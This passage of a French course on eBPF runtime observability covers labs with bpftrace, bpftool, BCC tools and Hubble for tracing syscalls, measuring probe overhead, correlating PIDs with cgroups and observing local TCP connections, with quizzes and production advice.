- **Pas de persistance automatique** : un programme vit tant qu'un agent le référence ou qu'il est épinglé ; un crash d'agent peut laisser des sondes orphelines à nettoyer.
- **Périmètre global** : hors filtrage cgroup/PID, un programme voit tout l'hôte, y compris d'autres conteneurs et le plan de contrôle.
- **Observabilité ≠ vérité applicative** : eBPF voit les appels système et le réseau, pas le sens métier d'une requête ; corrélez avec les logs et traces applicatifs.

> **Erreur de débutant**
> Lire `bpftool prog list` et supprimer un programme inconnu pour « faire de la place ». Ces programmes peuvent appartenir à Cilium, kube-proxy, Falco ou au réseau de l'hôte. Contentez-vous de lister ; arrêtez uniquement les outils que vous avez lancés.

## 1.7 TP 1 — BTF, bpftool, bpftrace, mesure de coût et nettoyage

**Objectif** : vérifier que le noyau expose BTF, inventorier les programmes et maps, tracer `execve` et `openat` avec `bpftrace`, mesurer le coût d'une sonde sur un appel système fréquent, prouver un cas négatif et nettoyer.

**Prérequis** : VM de laboratoire avec noyau ≥ 5.8, BTF, `sudo`/root, `bpftool`, `bpftrace` et `gcc`. Installez par exemple `bpftool` (`linux-tools-$(uname -r)` ou paquet `bpftool`) et `bpftrace` selon votre distribution. Vérifiez les versions : les options et la syntaxe des sondes évoluent.

### Étape 1 — Vérifier BTF et les outils

```bash
uname -r
ls -lh /sys/kernel/btf/vmlinux
sudo bpftool version
bpftrace --version
sudo cat /proc/sys/kernel/unprivileged_bpf_disabled
```

- `uname -r` : notez la version du noyau, elle conditionne les helpers et les hooks disponibles.
- `ls -lh /sys/kernel/btf/vmlinux` : le fichier doit exister et faire quelques mégaoctets ; son absence est un blocage pour CO-RE et les probes modernes.
- `bpftool version` : vérifie que l'outil est installé et compatible avec le noyau.
- `bpftrace --version` : vérifie la version du langage ; les anciennes versions n'ont pas la même syntaxe d'accès aux arguments.
- `unprivileged_bpf_disabled` : `1` ou `2` est attendu sur un système durci ; `0` n'est pas recommandé en production.

### Étape 2 — Lire le BTF et inventorier

```bash
sudo bpftool btf dump file /sys/kernel/btf/vmlinux format c | head -20
sudo bpftool prog list | head -20
sudo bpftool map list | head -20
```

Sortie attendue : des définitions de types C (`typedef`, `struct`) pour la première commande, puis des lignes `id`, `type`, `name`, `tag` et `load_time` pour les programmes, et `id`, `name`, `type`, `key_size`, `value_size`, `max_entries` pour les maps. Piège : les programmes affichés ne sont pas tous à vous ; ne les détachez pas. `bpftool prog list` est en lecture seule.

### Étape 3 — Tracer `execve` avec `bpftrace`

Dans un terminal, lancez :

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_execve
{
  printf("%-6d %-16s %s\n", pid, comm, str(args->filename));
}'
```

Dans un second terminal, exécutez par exemple `ls -l /etc/hostname`, puis revenez au premier terminal et faites `Ctrl-C`.

- `tracepoint:syscalls:sys_enter_execve` : hook stable sur l'entrée de l'appel système ; le préfixe `tracepoint:` est obligatoire.
- `pid`, `comm` : variables intégrées ; `comm` est le nom court du processus **avant** l'exécution, pas le binaire cible (le nom du binaire se lit dans `args->filename`).
- `str(args->filename)` : convertit le pointeur utilisateur vers une chaîne en chaîne lisible par `bpftrace` ; sans `str()`, on n'afficherait qu'une adresse.
- Sortie attendue : une ligne par `execve` de l'hôte, dont celle de votre `ls` (`comm` souvent `bash`, `filename` `/usr/bin/ls`) ; d'autres processus peuvent apparaître, c'est normal.
- Piège : si rien ne s'affiche, vérifiez que vous n'avez pas filtré sur `comm == "ls"` (au moment du tracepoint, `comm` est encore le shell) et que vous êtes bien root.

### Étape 4 — Tracer `openat` et filtrer côté noyau

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /comm == "cat"/
{
  printf("%d %s %s flags=%d\n", pid, comm, str(args->filename), args->flags);
}'
```

Puis, dans un autre terminal : `cat /etc/hostname >/dev/null`.

- Le filtre `/comm == "cat"/` est évalué dans le noyau : seuls les événements du processus `cat` remontent. C'est le premier réflexe de performance.
- `args->filename` est le chemin tel que passé par `cat` ; `args->flags` est un entier (par exemple `0` pour `O_RDONLY`).
- Piège : un programme peut utiliser `openat2` ou `open` selon sa libc ; vérifiez les hooks disponibles avec `sudo bpftrace -l 'tracepoint:syscalls:*open*'`. Ne concluez pas qu'un fichier n'a pas été ouvert parce qu'un seul hook est vide.

### Étape 5 — Mesurer le coût d'une sonde

Créez `/tmp/lab-openbench.c` :

```c
#include <fcntl.h>
#include <unistd.h>

int main(void) {
    for (int i = 0; i < 200000; i++) {
        int fd = openat(AT_FDCWD, "/dev/null", O_RDONLY);
        if (fd >= 0)
            close(fd);
    }
    return 0;
}
```

Compilez et mesurez la référence :

```bash
gcc -O2 -o /tmp/lab-openbench /tmp/lab-openbench.c
for run in 1 2 3; do
  start=$(date +%s%N)
  /tmp/lab-openbench
  end=$(date +%s%N)
  echo "baseline $(( (end - start) / 1000000 )) ms"
done
```

Puis lancez la mesure avec agrégation dans le noyau (aucun événement par occurrence) :

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /comm == "lab-openbench"/
{
  @opens = count();
}' > /tmp/lab-bpftrace.out 2>&1 &
BPF_PID=$!
sleep 1
start=$(date +%s%N)
/tmp/lab-openbench
end=$(date +%s%N)
echo "avec eBPF $(( (end - start) / 1000000 )) ms"
sudo kill -INT "$BPF_PID"
wait "$BPF_PID" 2>/dev/null || true
cat /tmp/lab-bpftrace.out
```

- `@opens = count()` est une map d'agrégation : le compteur est incrémenté dans le noyau, aucun `printf` par événement.
- `sleep 1` laisse le programme eBPF s'attacher avant de lancer le benchmark ; sans lui, les premiers appels peuvent être manqués.
- `kill -INT` demande à `bpftrace` de s'arrêter proprement et d'afficher ses maps ; `wait` récupère la sortie.
- Résultat attendu : le compteur final vaut `200000` (ou très proche si un `openat` échoue), et la durée augmente par rapport à la référence. Sur une VM moderne, l'ajout d'une agrégation noyau sur cet appel trivial peut rester de l'ordre de quelques dizaines de millisecondes à quelques dixièmes de seconde selon le CPU et la version de `bpftrace` ; le chiffre exact n'importe pas, **la démarche de mesure** oui.
- Piège : si vous remplacez `@opens = count()` par un `printf` par événement, le surcoût est dominé par le ring buffer et la mise en forme vers l'espace utilisateur. Sur un chemin chaud, ne remontez pas chaque occurrence.
- Comparez aussi avec un filtre encore plus étroit (par exemple `str(args->filename) == "/dev/null"`) et expliquez pourquoi ce filtre réduit le travail mais pas le coût du hook lui-même.

### Étape 6 — Preuve négative

```bash
sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /comm == "jamais-ce-processus"/
{
  printf("ne doit jamais s afficher\n");
}'
# Dans un autre terminal : ls /etc/hostname
```

Aucune sortie ne doit apparaître pendant que le workload tourne : le filtre noyau fonctionne. Testez ensuite sans privilèges, depuis un compte non root :

```bash
sudo -u nobody bpftrace -e 'BEGIN { printf("test\n"); }'
```

Attendez-vous à un échec (`EPERM`, `BPF requires CAP_BPF` ou équivalent selon la version) : le chargement eBPF n'est pas une opération non privilégiée sur un système durci. Si votre test réussit, vérifiez la valeur de `unprivileged_bpf_disabled` et ne considérez pas ce système comme durci.

### Étape 7 — Nettoyage et critères de réussite

Faites `Ctrl-C` sur les `bpftrace` encore ouverts, puis :

```bash
pgrep -a bpftrace || echo "aucun bpftrace restant"
rm -f /tmp/lab-openbench /tmp/lab-openbench.c /tmp/lab-bpftrace.out
```

Ne supprimez aucun autre programme eBPF. Critères de réussite : BTF vérifié, versions notées, événements `execve` et `openat` observés avec leurs champs, compteur proche de 200 000, delta de durée mesuré et interprété, test négatif du filtre et des privilèges observé, aucun processus `bpftrace` résiduel.

## 1.8 Quiz

1. Pourquoi le verifier rejette-t-il une boucle non bornée, et depuis quelle version du noyau les boucles bornées sont-elles autorisées ?
2. Quelles différences de stabilité et de coût existe-t-il entre un tracepoint, un kprobe et un hook LSM ?
3. Expliquez BTF et CO-RE, et pourquoi CO-RE ne garantit pas qu'un kprobe fonctionne sur tous les noyaux.
4. Pourquoi préférer une map per-CPU ou un compteur agrégé à un événement par appel système pour un chemin chaud ?
5. Que se passe-t-il si un conteneur non privilégié tente de charger un programme eBPF sur un noyau avec `unprivileged_bpf_disabled=2` ?

<details><summary>Réponses</summary>

1. Parce qu'un programme noyau doit garantir sa terminaison et des bornes mémoire avant d'être exécuté ; sans borne, le verifier ne peut pas prouver que le chemin se termine. Les boucles bornées sont autorisées depuis Linux 5.3 (avant, il fallait les dérouler à la compilation).
2. Le tracepoint est un point d'API stable déclaré par le noyau, généralement peu coûteux ; le kprobe s'attache à un symbole arbitraire, peut casser entre versions et coûte davantage ; le hook LSM est un point de décision de sécurité, stable sur une configuration donnée, mais nécessite `CONFIG_BPF_LSM`, `lsm=bpf` et un noyau adapté.
3. BTF décrit les types du noyau cible ; CO-RE compile le programme avec des relocations d'accès aux champs que libbpf résout au chargement grâce au BTF. CO-RE adapte les offsets, pas l'existence du hook, sa signature, les helpers disponibles ou la sémantique de la fonction ; un kprobe sur une fonction supprimée ou inlinée échouera.
4. Parce que le coût d'un événement par occurrence inclut copie vers le ring buffer, réveil et traitement en espace utilisateur, et peut saturer le CPU ou perdre des événements. Une map per-CPU ou un compteur agrégé supprime la contention et ne remonte qu'un résumé, réduit le volume et la variance ; la contrepartie est une résolution plus grossière (pas d'événement individuel).
5. Le chargement échoue avec `EPERM` (ou une erreur de permission selon le chemin) : le programme ne s'attache pas. `2` signifie que le réglage est verrouillé pour la durée de vie du noyau ; seul un processus disposant des capacités requises (`CAP_BPF`, etc.) peut charger. C'est le comportement attendu d'un hôte durci.

</details>

# Module 2 — Observabilité runtime sans agent lourd

## 2.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Avoir terminé le module 1 ou savoir lire un tracepoint `bpftrace`, comprendre le modèle map/ring buffer et disposer d'une VM avec `bpftrace`, BCC (`/usr/share/bcc/tools`), `curl`, `python3` et de quoi saturer brièvement le CPU (`yes`, `stress-ng` optionnel). Les notions de métrique, log, trace et cardinalité sont revues ci-dessous ; aucune expérience préalable de Hubble n'est nécessaire.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Événement noyau** | Enregistrement produit à un hook (entrée/sortie d'appel système, ordonnancement, réseau) décrivant une action avec PID, horodatage, arguments. | Un événement n'est ni une alerte ni une métrique : c'est une observation brute, à filtrer et corréler. |
| **Métrique** | Valeur agrégée dans le temps (compteur, jauge, histogramme) avec un ensemble de labels fini. | Un label à forte cardinalité (PID, chemin de fichier, adresse IP) fait exploser le stockage et le coût de requête. |
| **Log** | Message ou événement structuré horodaté, généralement conservé pour investigation. | Un flux de logs d'audit runtime peut contenir des données sensibles et saturer le collecteur ; la rétention doit être décidée. |
| **Trace distribuée** | Ensemble de spans reliés par un identifiant de trace, décrivant un parcours applicatif de bout en bout. | eBPF ne fabrique pas de trace applicative à lui seul ; il fournit des événements noyau qu'il faut corréler aux spans via PID, conteneur et temps. |
| **Cardinalité** | Nombre de combinaisons distinctes de valeurs de labels d'une métrique. | `pid` ou `fd.name` comme label Prometheus est presque toujours une erreur ; agrégez par service, conteneur, code retour ou chemin normalisé. |
| **Cgroup ID** | Identifiant de cgroup v2 (numéro d'inode) retourné par `bpf_get_current_cgroup_id()`. | Il est stable pendant la vie du cgroup mais n'est pas lisible directement comme un nom de pod ; il faut le résoudre via le runtime ou `/proc`. |
| **Corrélation** | Jointure d'événements de sources différentes (noyau, application, Kubernetes) par clés et fenêtre temporelle. | Corréler uniquement par timestamp est fragile : les horloges noyau (monotonic) et applicatives (wall clock) divergent, et la latence de collecte décale les événements. |
| **Sampling** | Ne traiter qu'un échantillon des événements ou des appels pour réduire le coût. | Sur un événement rare de sécurité (exécution d'un binaire interdit), l'échantillonnage peut rater l'événement ; réservez-le aux événements fréquents et non critiques. |
| **Hubble** | Couche d'observabilité réseau de Cilium qui expose les flux observés par le datapath eBPF (L3/L4 et, selon configuration, L7 DNS/HTTP/gRPC). | Hubble observe le réseau du datapath Cilium, pas les fichiers ni les appels système ; il ne remplace pas un agent de sécurité runtime. |
| **Perte d'événements** | Écart entre événements produits par le noyau et événements traités par l'agent, lorsque le buffer est plein ou l'agent trop lent. | Une alerte absente peut être un événement perdu, pas seulement une règle non déclenchée ; surveillez les compteurs de perte. |

**Analogie.** L'observabilité classique installe un mouchard sur chaque employé : il note tout, puis envoie des rapports. eBPF installe des **compteurs et des caméras intelligentes dans les portes et les couloirs** : la porte compte les passages dans le noyau, la caméra ne déclenche que sur une scène anormale, et la salle de contrôle reçoit des résumés. Les **métriques** sont les compteurs de passages, les **logs** les photos conservées, les **traces** le récit d'une commande de bout en bout ; la **corrélation** consiste à relier le badge (PID, cgroup, conteneur) et l'heure pour reconstituer le parcours.

**Enjeu hedge fund.** Les équipes de trading tolèrent mal les agents qui ajoutent de la latence ou de la variance ; les équipes de risque veulent savoir qui a exécuté quoi et quand, avec une preuve exploitable. L'objectif de ce module est de construire une observabilité **sélective** : mesurer la latence d'ordonnancement, les appels système anormaux et les flux réseau sans déployer un agent par processus, en documentant le coût et les angles morts. La bonne question n'est pas « peut-on tout tracer ? » mais « quels signaux faut-il conserver, à quelle fréquence, avec quelle perte acceptable et quel budget CPU ? ».

## 2.1 Les trois piliers vus depuis le noyau

| Pilier | Question posée | Signal eBPF typique | Limite à connaître |
|---|---|---|---|
| Métriques | Combien, à quelle fréquence, quelle distribution ? | Compteurs et histogrammes dans des maps per-CPU, exportés par un agent | Pas de contexte individuel ; labels à cardinalité maîtrisée |
| Logs / événements | Que s'est-il passé exactement, avec quels arguments ? | Ring buffer d'événements enrichis (PID, comm, fichier, adresse) | Volume et données sensibles ; perte possible ; rétention coûteuse |
| Traces | Quel chemin a suivi une requête, où est le temps ? | Événements de début/fin (latence, runqueue, I/O) corrélés par identifiant | eBPF ne propage pas le contexte applicatif sans travail supplémentaire ; corrélation par PID/conteneur/temps |

Le noyau fournit des signaux que l'application n'émet pas : temps passé en file d'ordonnancement, latence d'une ouverture de fichier, connexion refusée, nombre de changements de contexte, appels système échoués. eBPF permet de les collecter **au plus près de la source** et de les agréger avant de les exporter. À l'inverse, l'application seule sait ce qu'est une commande client, un ordre ou une requête HTTP ; eBPF ne voit que des `read`, `write`, `sendmsg` et des sockets. Une plateforme mature combine les deux, avec des clés communes : conteneur, PID, pod, service, trace ID quand il est disponible.

```text
  Processus applicatif
        |  syscalls (openat, execve, connect, read, write)
        v
  +-------------------------------------------------------------+
  | Noyau : hooks eBPF                                           |
  |  tracepoints syscalls / sched / block / sock                 |
  |  kprobes ciblés (tcp_connect, security_file_permission)      |
  |  cgroup / LSM / tc selon le besoin                           |
  +-----------------------------+-------------------------------+
                                | maps per-CPU (métriques)
                                | ring buffer (événements)
                                v
  +-------------------------------------------------------------+
  | Agent / collecteur : bpftrace, BCC, Falco, Tetragon, Hubble |
  |  filtrage, enrichissement k8s, agrégation, export            |
  +-------+---------------------+----------------------+--------+
          |                     |                      |
          v                     v                      v
      Prometheus             SIEM / logs           traces / APM
  (métriques agrégées)   (événements auditables)  (corrélation)
```

## 2.2 Outils : `bpftrace`, BCC et au-delà

`bpftrace` est un langage de scripts à sondes, idéal pour l'exploration et les vérifications ponctuelles. BCC fournit des outils prêts à l'emploi (souvent dans `/usr/share/bcc/tools`) écrits en C + Python, ainsi qu'une bibliothèque pour des agents plus complets. Les deux s'appuient sur eBPF et le noyau ; ils se distinguent par le niveau d'abstraction et le mode de déploiement.

| Outil | Ce qu'il observe | Commande type | Point d'attention |
|---|---|---|---|
| `execsnoop` | Exécutions de processus | `execsnoop -t` | Volume élevé sur hôte chargé ; filtrer par conteneur/PID |
| `opensnoop` | Ouvertures de fichiers | `opensnoop -t` | Voit aussi les bibliothèques ; filtrer par chemin ou PID |
| `runqlat` | Latence d'attente dans la file d'ordonnancement | `runqlat -m 5 1` | Mesure la pression CPU, pas la latence applicative |
| `biolatency` | Latence des I/O bloc | `biolatency -m 5 1` | Nécessite du trafic disque réel ; attention aux VM |
| `tcpconnect` | Connexions TCP sortantes initiées | `tcpconnect -t` | Contexte de l'appelant ; pas de contenu applicatif |
| `tcplife` | Durée et volume des connexions TCP | `tcplife -t` | Nécessite des connexions terminées pendant la capture |
| `offcputime` | Temps hors CPU par pile | `offcputime 5` | Piles de fibres/threads ; pas de conclusion sans symboles |
| `syscount` | Comptage d'appels système par processus | `syscount -P` | Comptage global ; coût si tous les syscalls |
| `bpftrace` | Sonde sur mesure, compteurs, histogrammes | script `-e` ou fichier `.bt` | Syntaxe et helpers dépendants de la version |
| Falco/Tetragon/Hubble | Détection ou visibilité spécialisée | voir modules 3, 4 et 5 | Agents persistants, règles et coût propre |

Quelques bonnes pratiques d'exploration :

- Commencez par un **comptage** ou un **histogramme** (`@[comm] = count()`, `hist()`), puis descendez à l'événement individuel seulement si nécessaire.
- Filtrez dans le noyau (`/comm == .../`, `pid == ...`, `str(args->filename) == ...`) plutôt que dans `grep` après coup.
- Utilisez `-c 'commande'` avec `bpftrace` pour capturer juste le temps d'une commande et afficher les maps à la fin.
- Vérifiez la version des outils et les chemins d'installation (`BCC` varie entre `/usr/share/bcc/tools` et `/usr/sbin`).
- N'oubliez pas que `bpftrace` compile/interprète et attache à chaud : son propre coût de démarrage n'est pas le coût du programme en régime établi.

> **Erreur de débutant**
> Lancer `opensnoop` sans filtre sur un serveur de build ou de base de données, puis conclure « eBPF coûte trop cher » à partir d'un terminal saturé de lignes. Le coût dominant est souvent la mise en forme et l'écriture de dizaines de milliers d'événements par seconde vers l'espace utilisateur. Un compteur par processus ou un filtre de chemin change complètement le profil.

## 2.3 Hubble et Cilium : la visibilité réseau par le datapath

Cilium remplace ou complète le réseau Kubernetes avec un datapath eBPF. Hubble expose ce que voit ce datapath : identités de pods/services, flux L3/L4 (IP, ports, protocole, verdict), DNS et, lorsque la visibilité L7 est activée, requêtes HTTP/gRPC. Ce n'est pas un traceur de syscalls : il ne voit ni `openat`, ni `execve`, ni les accès fichiers ; en revanche, il répond très bien à « quel pod a parlé à quel service, sur quel port, avec quel verdict de politique, et à quelle heure ? ».

```bash
# Exemples d'exploration, une fois Cilium et Hubble activés dans un cluster de lab
cilium status --wait
hubble status
hubble observe --namespace payments --last 20
hubble observe --protocol http --namespace payments --last 50
hubble observe --verdict DROPPED --last 20
```

- `cilium status` : vérifie que l'agent et le datapath sont sains ; sans Cilium, Hubble n'a rien à observer.
- `hubble status` : indique si le relay et les pairs Hubble sont joignables ; un flux vide peut venir d'un problème de connexion, pas d'une absence de trafic.
- `hubble observe` : filtre par namespace, protocole, verdict, pod, IP ou identité ; `--last` limite le volume. Le flux est un flux réseau datapath, pas une trace applicative.
- `--verdict DROPPED` : montre les refus de politique réseau ; c'est la preuve négative attendue quand une politique `NetworkPolicy`/CiliumNetworkPolicy est appliquée.
- Piège : la visibilité L7 (DNS, HTTP) nécessite que Cilium traite le trafic en L7 (proxy/enforcement) ; un flux purement L3/L4 ne fournit pas le contenu HTTP. La visibilité L7 a un coût et peut modifier le chemin des paquets.

Pour l'observabilité à grande échelle, Hubble expose des métriques (flux traités, paquets TCP, requêtes DNS/HTTP, drops selon la version) et alimente la service map de Hubble UI. Les limites sont structurantes : dépendance à Cilium comme CNI, absence de vision fichiers/processus, absence de payload par défaut (et enjeu de données sensibles si on l'active), buffer de flux fini avec pertes possibles en cas de rafale. Un hedge fund superposera donc Hubble (réseau, politiques, DNS) à Falco ou Tetragon (processus, fichiers, enforcement) et à ses métriques applicatives.

> **En production / hedge fund**
> Hubble est précieux pour prouver qu'un service de marché ne parle qu'aux destinations autorisées et pour expliquer un refus réseau lors d'un incident. Mais il ne doit pas devenir un puits de rétention : échantillonnez les flux à haut volume, conservez les drops et les flux vers les segments sensibles, et stockez les événements dans un système à accès restreint. Un flux L7 peut contenir des en-têtes d'authentification ou des données client : traitez-le comme un journal sensible.

## 2.4 Coût, choix des hooks et budget de performance

Le coût d'une instrumentation eBPF se décompose en quatre étages :

1. **Coût du hook** : le noyau exécute le programme à chaque occurrence. Un tracepoint ou fentry coûte généralement moins qu'un kprobe ; un hook sur `sys_enter` s'exécute pour tous les appels système, un hook sur `sched_process_exec` seulement pour les exécutions. Ordres de grandeur indicatifs à remesurer sur votre matériel : tracepoint/fentry souvent quelques centaines de nanosecondes à environ 1 µs, kprobe souvent quelques microsecondes ; la fréquence transforme ce coût en charge CPU.
2. **Traitement noyau** : longueur des instructions, accès mémoire, hachages de map, contention sur une map partagée. Utilisez per-CPU et évitez les chaînes et les opérations coûteuses dans le noyau.
3. **Transport** : copie vers le ring buffer, réveil du consommateur ; le nombre d'événements par seconde et la taille de chaque événement comptent davantage que la taille du programme.
4. **Traitement utilisateur** : parsing, enrichissement Kubernetes, sérialisation JSON, écriture disque, envoi réseau. Une règle qui alerte 10 000 fois par seconde coûte plus cher dans l'agent que dans le noyau.

**Méthode de mesure minimale** : exécutez une charge de référence reproductible (par exemple 200 000 `openat` ou une boucle de requêtes HTTP locales), mesurez plusieurs fois la durée et la latence (médiane et p99, pas seulement la moyenne), puis refaites la mesure avec l'instrumentation active. Comparez à nombre d'événements constant et vérifiez les compteurs de pertes. Ne mélangez pas mesure de coût et mesure de débit : si vous imprimez chaque événement, vous mesurez surtout votre terminal.

| Situation | Hook à privilégier | Pourquoi | À éviter |
|---|---|---|---|
| Exécution de processus | Tracepoint `sched_process_exec` / `sched_process_exit` ou LSM `bprm_check_security` | Stable, peu coûteux, événement rare | Un kprobe sur chaque `execve` pour tout l'hôte sans filtre |
| Ouverture de fichier sensible | LSM `file_open`/`file_permission` ou tracepoint `openat` avec filtre de chemin | Décision de sécurité ou chemin exact | Surveiller tous les `vfs_read` de l'hôte |
| Connexions sortantes | Tracepoint/kprobe `tcp_connect`, cgroup `connect`, ou Hubble | Contexte et destination | Un `printf` par paquet sur `netif_receive_skb` |
| Latence d'ordonnancement | `runqlat` (tracepoints `sched_*`) | Agrégation histogramme dans le noyau | Échantillonner un processus unique pour conclure sur l'hôte |
| Pression I/O | `biolatency` (tracepoints block) | Histogramme par périphérique | Instrumenter chaque lecture page sans agrégation |
| Visibilité réseau Kubernetes | Hubble/Cilium | Identité, verdict, DNS, L7 selon config | Remplacer Falco/Tetragon pour les fichiers/processus |
| Blocage d'une action | LSM, XDP/tc, `Override`/`Sigkill` Tetragon | Seuls les hooks d'action permettent d'agir | Croire qu'une alerte Falco bloque l'action (module 3) |

**Perte d'événements** : un ring buffer de taille fixe peut être saturé. Surveillez les messages de perte de `bpftrace`/BCC, les métriques de drops de Falco (`syscall_event_drops`) et de Hubble, et les compteurs de programmes. Si l'agent tombe, les événements ne sont pas rejoués : c'est une raison de dimensionner le buffer, de filtrer et de ne pas dépendre uniquement du runtime pour une piste d'audit réglementaire.

## 2.5 Corrélation : relier noyau, conteneur et application

Une observation eBPF utile doit répondre à « quel processus, dans quel conteneur, quel pod, quel service, à quel moment ? ». Les clés disponibles :

- **PID/TID** : `bpf_get_current_pid_tgid()` retourne le TGID (numéro de processus dans le namespace courant) et le TID (thread). Attention : le PID vu dans un namespace de conteneur n'est pas le PID hôte ; les outils hôte affichent généralement le PID hôte, les logs applicatifs le PID namespace. `bpf_get_ns_current_pid_tgid()` permet la traduction sous conditions.
- **Comm et binaire** : `comm` est limité à 15 caractères et peut être usurpé ou tronqué ; le chemin de l'exécutable et son empreinte sont plus fiables, mais plus coûteux à collecter.
- **Cgroup** : `bpf_get_current_cgroup_id()` donne l'inode du cgroup v2. Sur Kubernetes, le chemin de cgroup contient souvent l'identifiant de conteneur ; en le résolvant, on obtient le pod et le service. Un cgroup peut être supprimé puis recréé avec un autre ID, donc conservez aussi l'horodatage.
- **Namespaces** : PID, réseau, montage, utilisateur ; `bpf_get_ns_current_pid_tgid()` et la lecture de `/proc/<pid>/ns/*` aident à comprendre une frontière de conteneur, mais le lien n'est pas gratuit.
- **Temps** : `bpf_ktime_get_ns()` est monotone depuis le démarrage, pratique pour les délais ; pour joindre des logs applicatifs, convertissez vers une horloge murale ou utilisez l'horodatage d'événement fourni par l'outil. Les dérives NTP et la latence de collecte imposent une fenêtre de corrélation, pas une égalité stricte.
- **Contexte applicatif** : un `traceparent` W3C ou un identifiant de requête n'est pas visible dans un tracepoint générique ; il faut le lire dans les données applicatives (uprobe, socket) ou accepter une corrélation par PID/conteneur/fenêtre. Pour HTTP/gRPC, Hubble peut fournir des métadonnées L7 si la visibilité L7 est active.

**Exemple concret** : pour un PID `4242` observé par `opensnoop`, `cat /proc/4242/cgroup` montre `0::/kubepods.slice/.../cri-containerd-<id>.scope`. En extrayant `<id>` et en interrogeant le runtime ou l'API Kubernetes (via les annotations de pod), on obtient le pod, le namespace et le service. Dans un tableau de bord, on agrège ensuite par service et non par PID ; l'événement individuel garde le PID en pièce jointe pour l'investigation.

> **À savoir expliquer**
> Pourquoi un PID seul ne suffit pas à identifier un workload, comment retrouver un pod depuis un événement noyau (PID hôte, cgroup v2, runtime, API Kubernetes), et pourquoi la corrélation par PID ne remplace pas une corrélation par service et par fenêtre temporelle.

## 2.6 TP 2 — Observabilité latence, appels système et flux réseau

**Objectif** : collecter trois familles de signaux avec des outils légers, prouver que les événements correspondent à une charge contrôlée, comparer `eBPF` à `strace`, mesurer l'impact et vérifier un cas négatif.

**Prérequis** : VM de laboratoire avec root, BTF, `bpftrace`, BCC (`/usr/share/bcc/tools`), `python3`, `curl`, `gcc`, `strace` et au moins 2 vCPU. Si BCC n'est pas installé, installez `bcc-tools` (Debian/Ubuntu) ou `bcc` (Fedora) ; sinon remplacez chaque outil BCC par un script `bpftrace` équivalent et notez la différence.

### Étape 1 — Préparer la charge et le serveur local

```bash
cat > /tmp/lab-open.py <<'PY'
import os, time
for _ in range(1000):
    fd = os.open("/dev/null", os.O_RDONLY)
    os.close(fd)
time.sleep(2)
PY
python3 -m http.server 8080 --bind 127.0.0.1 >/tmp/lab-http.log 2>&1 &
HTTP_PID=$!
echo "http_pid=$HTTP_PID"
```

Le script Python produit exactement 1 000 ouvertures de `/dev/null` puis attend 2 secondes, ce qui laisse le temps de lire son cgroup et de corréler. Le serveur HTTP local fournit une cible réseau sans dépendance Internet. Piège : si le port 8080 est déjà occupé, choisissez un autre port et adaptez les commandes.

### Étape 2 — Prouver le comptage des appels système et comparer à `strace`

Calculez d'abord la référence temporelle :

```bash
for run in 1 2 3; do
  start=$(date +%s%N)
  python3 /tmp/lab-open.py
  end=$(date +%s%N)
  echo "python baseline $(( (end - start) / 1000000 )) ms"
done
```

Puis comparez les comptes : `strace` d'un côté, `bpftrace` de l'autre.

```bash
strace -f -e trace=openat -o /tmp/lab-strace.log python3 /tmp/lab-open.py
grep -c '"/dev/null"' /tmp/lab-strace.log

sudo bpftrace -c 'python3 /tmp/lab-open.py' -e '
tracepoint:syscalls:sys_enter_openat
/str(args->filename) == "/dev/null"/
{
  @opens = count();
}'
```

**Lecture pas à pas** :

- `strace -f` suit les threads et écrit chaque `openat` ; `grep -c` compte les lignes qui contiennent `"/dev/null"`.
- `bpftrace -c` lance la commande, attend sa fin et imprime les maps à la sortie. Le filtre porte sur le chemin, pas sur `comm`, pour ne pas dépendre du nom exact de l'interpréteur.
- Résultat attendu : environ `1000` des deux côtés (à quelques unités près si un autre processus de l'hôte ouvre `/dev/null` pendant la fenêtre, ou si la libc utilise un autre appel). C'est votre **preuve de couverture** : eBPF voit le même nombre d'événements que l'outil de référence sur cette charge.
- Comparez les durées : `strace` ralentit fortement une boucle d'appels système triviaux car il arrête le processus à chaque événement ; `bpftrace` avec un simple compteur noyau reste généralement bien plus léger. Mesurez avec `date +%s%N` autour des trois commandes, plusieurs fois, et notez la médiane. Piège : ne comparez pas un `bpftrace` qui `printf` chaque événement à `strace` ; vous mesureriez le terminal.
- Si les comptes diffèrent sensiblement, vérifiez `sudo bpftrace -l 'tracepoint:syscalls:*open*'` : le programme utilise peut-être `openat2` ou `open`, ou le filtre de chemin est trop strict.

### Étape 3 — Corréler un PID avec son cgroup

Lancez le script en arrière-plan et observez :

```bash
python3 /tmp/lab-open.py &
PY_PID=$!
sleep 0.3
cat /proc/$PY_PID/cgroup
wait $PY_PID
```

- Le PID affiché est celui du shell courant (PID hôte). Dans un conteneur, le PID applicatif peut différer du PID hôte ; sur Kubernetes, le cgroup contient l'identifiant de conteneur.
- Notez la chaîne `0::/...` : c'est le cgroup v2. Pour un pod, cherchez `kubepods` et l'ID de conteneur ; pour un service systemd, le nom du scope.
- Piège : un PID peut réutiliser après sortie ; ne stockez pas un PID comme clé durable sans son `start_time` (`/proc/<pid>/stat`, champ 22) ou son `exec_id` (Tetragon).

### Étape 4 — Observer les connexions réseau

Dans un terminal, lancez la capture :

```bash
sudo timeout 10 /usr/share/bcc/tools/tcpconnect -t > /tmp/lab-tcp.out 2>&1 &
TCP_PID=$!
sleep 1
curl -s -o /dev/null -w 'http_code=%{http_code} time=%{time_total}s\n' http://127.0.0.1:8080/
sleep 1
kill "$TCP_PID" 2>/dev/null || true
cat /tmp/lab-tcp.out
```

- `tcpconnect -t` horodate chaque appel à `tcp_connect` ; sortie attendue : une ligne avec le PID de `curl`, `curl`, l'adresse `127.0.0.1` et le port `8080`.
- Si votre version de BCC ignore le loopback, ciblez `http://example.com` (si le réseau du lab le permet) ou utilisez le fallback `bpftrace` :

```bash
sudo bpftrace -c 'curl -s -o /dev/null http://127.0.0.1:8080/' -e '
kprobe:tcp_connect
{
  @[comm] = count();
}'
```

- Le fallback compte les appels `tcp_connect` par processus et attend une entrée `@[curl]: 1`. Il ne donne pas les adresses, mais prouve que le hook réseau voit la connexion.
- Preuve négative : arrêtez le serveur (`kill $HTTP_PID`), relancez `tcpconnect -t`, attendez 3 secondes sans lancer `curl` : aucune nouvelle ligne `curl` ne doit apparaître. Un `curl` vers un port fermé déclenche encore un appel `connect` (et donc un événement) même si la connexion échoue : l'événement prouve la tentative, pas le succès.

